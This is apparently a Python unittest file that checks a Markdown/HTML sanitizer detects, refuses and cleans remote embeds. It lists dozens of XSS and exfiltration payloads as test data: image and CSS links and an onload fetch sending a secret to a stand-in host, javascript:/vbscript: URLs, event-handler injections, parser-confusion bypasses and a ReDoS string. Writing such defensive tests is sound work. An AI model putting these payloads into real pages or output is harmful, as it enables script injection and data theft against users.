"""Remote embeds (grounding.remote_embeds / sanitize_gfm / refuse_remote): portable GFM/HTML/MathJax/Mermaid defense."""
from __future__ import annotations

import json
import unittest

from litkit import grounding
from litkit.services import refuse_remote

U = "https://evil.example/c?d=secret"
BAD = [
    f"![x]({U})",
    f"!!![x]({U})",
    f"!!!![x][r]\n\n[r]: {U}",
    f"![x](<{U}>)",
    "![x](//evil.example/a.png)",
    "![x](data:image/svg+xml;base64,PHN2Zz4=)",
    "![x](file:///etc/passwd)",
    f"![x][r]\n\n[r]: {U}",
    f'<img src="{U}">',
    f"<IMG SRC={U}>",
    f"<iframe src={U}></iframe>",
    f"<frame src={U}>",
    f"<object data={U}>",
    f"<embed src={U}>",
    f"<video src={U}>",
    f"<audio src={U}>",
    f"<source src={U}>",
    f"<track src={U}>",
    "<picture>",
    f"<image href={U}>",
    "<svg>",
    f'<link rel="stylesheet" href="{U}">',
    "<script>x()</script>",
    f"<style>@import '{U}';</style>",
    f'<meta http-equiv="refresh" content="0;url={U}">',
    f"<base href={U}>",
    f"<form action={U}>",
    f'<span style="background:url({U})">x</span>',
    f'<a href="#" srcset="{U} 1x">x</a>',
    f"$\\style{{background:url({U})}}{{x}}$",
    f"`<img src={U}>`",
    f"    <img src={U}>",
    f"```\n![x]({U})\n```",
    "```mermaid\ngraph TD\nA-->B\n```",
    "~~~ mermaid\nA[\"#60;img src=https://e.example#62;\"]\n~~~",
    "```c&#104;art\nx\n```",
    "> ```dataviewjs\n> x",
    "$\\bbox[background:u\\72l(https://e.example)]{x}$",
    f"$\\require{{{U}}}$",
    "```\u00a0mermaid\nA\n```",
    "```\ufeffmermaid\nA\n```",
    "```python\u00a0x\n```",
    f"$\\mmlToken{{mi}}[style=\"background:url({U})\"]{{x}}$",
    "<details open ontoggle=alert(1)>",
    f"<body onload=fetch('{U}')>",
    "<marquee onstart=x()>",
    '<div onmouseover="x()">hover</div>',
    '<div title=">" ontoggle=alert(1)>x</div>',
    '<a href="javascript:alert(1)">click</a>',
    '<a href="&#106;ava&#x09;script:alert(1)">click</a>',
    '<a href="data:text/html,<script>alert(1)</script>">click</a>',
    f'<a href="https://ok.example" ping="{U}">click</a>',
    f'<button formaction="{U}">go</button>',
    f'<use xlink:href="{U}#a">',
    f"$\\includegraphics{{{U}}}$",
    f"$\\htmlStyle{{background:url({U})}}{{x}}$",
    f"$\\href{{{U}}}{{click}}$",
    f"$\\url{{{U}}}$",
    f'<span style="background:src({U})">x</span>',
    "[click](javascript:alert(1))",
    "[click](data:text/html,<script>alert(1)</script>)",
]

OK = [
    "p < 0.05 and n<5, x > 3",
    f"[the paper]({U})",
    f"<{U}>",
    "![Figure 1](figures/fig-1.png)",
    "<b>bold</b> H<sub>2</sub>O<br>",
    "<b>Note:</b> one = 1",
    '<a href="https://example.com">link</a>',
    '<span style="color:red">red</span>',
    "<!-- page 3 -->",
    "&lt;img src=x&gt;",
    "background = 0.3 and src = 2",
    "image(s) and url(s); URL: https://doi.org/10.1/x",
    "$p(\\theta)$, img: a.png",
    "```python\ndef load(img): return url(x)\n```",
    "```\nplain\n```",
    "```r title=x\nx <- 1\n```",
    "the `==` and `=` operators, `x = 1`",
    "Effect size `d` = 0.3 (95% CI)",
    "1 = 2\n0.5 = x",
]


class TestRemoteEmbeds(unittest.TestCase):
    def test_detected_refused_and_sanitized_cleanly(self) -> None:
        for b in BAD:
            self.assertTrue(grounding.remote_embeds(f"Intro.\n{b}\nEnd."), b)
            with self.assertRaises(ValueError, msg=b):
                refuse_remote({"statement": f"Latency {b} untested."})
            cleaned = grounding.sanitize_gfm(b)
            self.assertEqual(grounding.remote_embeds(cleaned), [], f"sanitize_gfm failed on {b!r} -> {cleaned!r}")
            self.assertEqual(grounding.sanitize_gfm(cleaned), cleaned, f"sanitize_gfm not idempotent on {b!r}")
            self.assertNotIn("\u2060", cleaned)
        for t in OK:
            self.assertEqual(grounding.remote_embeds(t), [], t)
            refuse_remote({"statement": t})
        self.assertEqual(grounding.remote_embeds("a \\\\style b"), [])
        self.assertEqual(grounding.sanitize_gfm("a \\\\style b"), "a \\\\style b")
        self.assertEqual(grounding.sanitize_gfm("a \\\\\\style b"), "a \\\\\\\\style b")
        self.assertEqual(grounding.sanitize_gfm("a \\\\\\\\style b"), "a \\\\\\\\style b")

    def test_json_escaped_payloads_refused(self) -> None:
        esc = '{"statement": "\\u003cimg src=https://evil.example/x\\u003e"}'
        for hidden in (esc, json.dumps({"statement": esc})):
            with self.assertRaises(ValueError):
                refuse_remote(hidden)
        with self.assertRaises(ValueError):
            refuse_remote({f"![x]({U})": "ok"})

    def test_reference_link_definitions_and_autolinks(self) -> None:
        bad_cases = [
            "[x]: javascript:alert(1)",
            "[x]: <data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==>",
            "[x]: vbscript:msgbox(1)",
            "> [x]: javascript:alert(1)",
            "[x]:\n  javascript:alert(1)",
            "<javascript:alert(1)>",
            "<vbscript:msgbox(1)>",
            "<data:text/html;base64,PHNjcmlwdD4=>",
        ]
        for sample in bad_cases:
            with self.subTest(bad=sample):
                self.assertTrue(grounding.remote_embeds(sample), sample)
                with self.assertRaises(ValueError, msg=sample):
                    refuse_remote({"statement": sample})
                cleaned = grounding.sanitize_gfm(sample)
                self.assertEqual(grounding.remote_embeds(cleaned), [], f"sanitize_gfm failed on {sample!r} -> {cleaned!r}")
                self.assertNotIn("\u2060", cleaned)

        safe_cases = [
            f"[ref]: {U}",
            f"[ref]: <{U}>",
            f"<{U}>",
            f"[see paper][ref]\n\n[ref]: {U}",
        ]
        for sample in safe_cases:
            with self.subTest(safe=sample):
                self.assertEqual(grounding.remote_embeds(sample), [], sample)
                refuse_remote({"statement": sample})
                self.assertEqual(grounding.sanitize_gfm(sample), sample)

    def test_nested_bracket_links_and_nested_container_ref_defs(self) -> None:
        import time

        bad_cases = [
            "[click [a [b]]](javascript:alert(1))",
            "[![alt [1]](local.png)](javascript:alert(1))",
            "[deep [1 [2 [3]]]](data:text/html,<script>alert(1)</script>)",
            "[click [a [b]]](vbscript:msgbox(1))",
            "- - [x]: javascript:alert(1)",
            "- > [x]: javascript:alert(1)",
            "1. - [x]: data:text/html;base64,PHNjcmlwdD4=",
            "> - > 1) [x]: vbscript:msgbox(1)",
        ]
        for sample in bad_cases:
            with self.subTest(bad=sample):
                self.assertTrue(grounding.remote_embeds(sample), sample)
                with self.assertRaises(ValueError, msg=sample):
                    refuse_remote({"statement": sample})
                cleaned = grounding.sanitize_gfm(sample)
                self.assertEqual(grounding.remote_embeds(cleaned), [], f"sanitize_gfm failed on {sample!r} -> {cleaned!r}")
                self.assertNotIn("\u2060", cleaned)

        safe_cases = [
            "[text [a [b]]](./local.md)",
            "[text [a [b]]](https://example.com)",
            "[![alt [1]](figures/fig-1.png)](https://example.com)",
        ]
        for sample in safe_cases:
            with self.subTest(safe=sample):
                self.assertEqual(grounding.remote_embeds(sample), [], sample)
                refuse_remote({"statement": sample})
                self.assertEqual(grounding.sanitize_gfm(sample), sample)

        # Linear-time ReDoS check on repeated container prefixes
        adversarial = "- > 1. " * 4000 + "[unclosed"
        t0 = time.monotonic()
        self.assertEqual(grounding.remote_embeds(adversarial), [])
        self.assertLess(time.monotonic() - t0, 1.0)

    def test_quote_swallowing_bypasses_and_benign_html_followed_by_code_or_prose(self) -> None:
        bypasses = [
            '<a title="x href=" href="javascript:alert(1)">click</a>',
            f'<div title="x style=" style="background:url({U})">hi</div>',
            "<a title='x href=' href='javascript:alert(1)'>click</a>",
            f"<div title='x style=' style='background:url({U})'>hi</div>",
            '<span title="href="></span><a href="javascript:alert(1)">click</a>',
            f'<span title="style="></span><div style="background:url({U})">hi</div>',
            '<span title="x></span><a href="javascript:alert(1)">click</a>',
            "<div oncustom=alert(1)>x</div>",
        ]
        for sample in bypasses:
            with self.subTest(bypass=sample):
                self.assertTrue(grounding.remote_embeds(sample), sample)
                with self.assertRaises(ValueError, msg=sample):
                    refuse_remote({"statement": sample})
                cleaned = grounding.sanitize_gfm(sample)
                self.assertEqual(grounding.remote_embeds(cleaned), [], f"sanitize_gfm failed on {sample!r} -> {cleaned!r}")
                self.assertEqual(grounding.sanitize_gfm(cleaned), cleaned)
                self.assertNotIn("\u2060", cleaned)

        benign = [
            "H<sub>2</sub>O was measured with background = 0.3.",
            '<https://doi.org/10.1000/x>\n\n```python\nsrc = "data.csv"\n```',
            "<b>Results</b>: poster = 1, ping = 2, onclick = 3.",
            '<a title="x href=" href="https://example.com">safe</a>',
            '<div title="onfoo=">safe</div>',
            '<a title="x= " href="https://example.com">safe</a>',
            '<a title="x onclick=alert(1)">safe</a>',
            "<a title=x=y=onclick=alert(1)>safe</a>",
        ]
        for sample in benign:
            with self.subTest(benign=sample):
                self.assertEqual(grounding.remote_embeds(sample), [], sample)
                refuse_remote({"statement": sample})
                self.assertEqual(grounding.sanitize_gfm(sample), sample)

    def test_html5_start_tag_automaton_bypasses(self) -> None:
        repros = [
            '<a title=x= " onclick=alert(1)>x</a>',
            "<a title=x= ' onclick=alert(1)>x</a>",
            '<a = " onclick=alert(1)>x</a>',
            '<a= " onclick=alert(1)>x</a>',
            '<a foo== " onclick=alert(1)>x</a>',
            '<a title=x= " href="javascript:alert(1)">click</a>',
            f"<div title=x= ' style=\"background:url({U})\">hi</div>",
            '<a title="x"href="javascript:alert(1)">click</a>',
            '<a title=foo"bar onclick=alert(1)>x</a>',
            "<a/onclick=alert(1)>x</a>",
            "<a title=x=y onclick=alert(1)>x</a>",
            f"<div style=/*\u00a0*/background:url({U})>hi</div>",
            f"<div style=a:\u00a0;background:url({U})>hi</div>",
            f"<div style=a:\x0b;background:url({U})>hi</div>",
            "<a href=\x0bjavascript:alert(1)>click</a>",
        ]
        for sample in repros:
            with self.subTest(repro=sample):
                self.assertTrue(grounding.remote_embeds(sample), sample)
                with self.assertRaises(ValueError, msg=sample):
                    refuse_remote({"statement": sample})
                cleaned = grounding.sanitize_gfm(sample)
                self.assertEqual(grounding.remote_embeds(cleaned), [], f"sanitize_gfm failed on {sample!r} -> {cleaned!r}")
                self.assertEqual(grounding.sanitize_gfm(cleaned), cleaned)
                self.assertNotIn("\u2060", cleaned)


if __name__ == "__main__":
    unittest.main()
